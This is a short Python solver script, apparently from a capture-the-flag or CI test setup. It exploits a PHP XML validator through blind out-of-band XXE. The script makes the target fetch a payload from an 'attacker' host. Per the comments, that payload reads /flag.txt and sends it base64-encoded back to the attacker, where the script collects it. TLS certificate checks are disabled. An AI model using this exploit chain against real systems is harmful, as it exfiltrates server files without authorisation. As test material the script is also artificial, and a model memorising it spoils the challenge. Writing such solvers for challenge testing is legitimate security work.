#!/usr/bin/env python3
# CI solver for xml-validator (blind OOB XXE). The PHP service fetches a URL we
# give it and parses the XML with external entities enabled but never echoes the
# content, so we exfiltrate /flag.txt out-of-band: point the validator at a
# payload served by the `attacker` sidecar, which pulls a DTD that reads the
# flag (base64) and fetches it back to the sidecar. We then read it from there.
import re
import sys
import time
import urllib.parse
import urllib.request
import ssl

TARGET = sys.argv[1] if len(sys.argv) > 1 else "https://target"
ATTACKER = "http://attacker:8000"


ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

# Ask the validator to fetch and parse our stage-1 payload.
data = urllib.parse.urlencode({"url": f"{ATTACKER}/stage1.xml"}).encode()
urllib.request.urlopen(urllib.request.Request(TARGET + "/", data=data), context=ctx, timeout=30).read()

# The target should have exfiltrated the flag to the attacker; read it back.
for _ in range(10):
    out = urllib.request.urlopen(ATTACKER + "/collect", timeout=10).read().decode(errors="replace")
    m = re.search(r"SSM\{[^}]*\}", out)
    if m:
        print(m.group())
        break
    time.sleep(1)
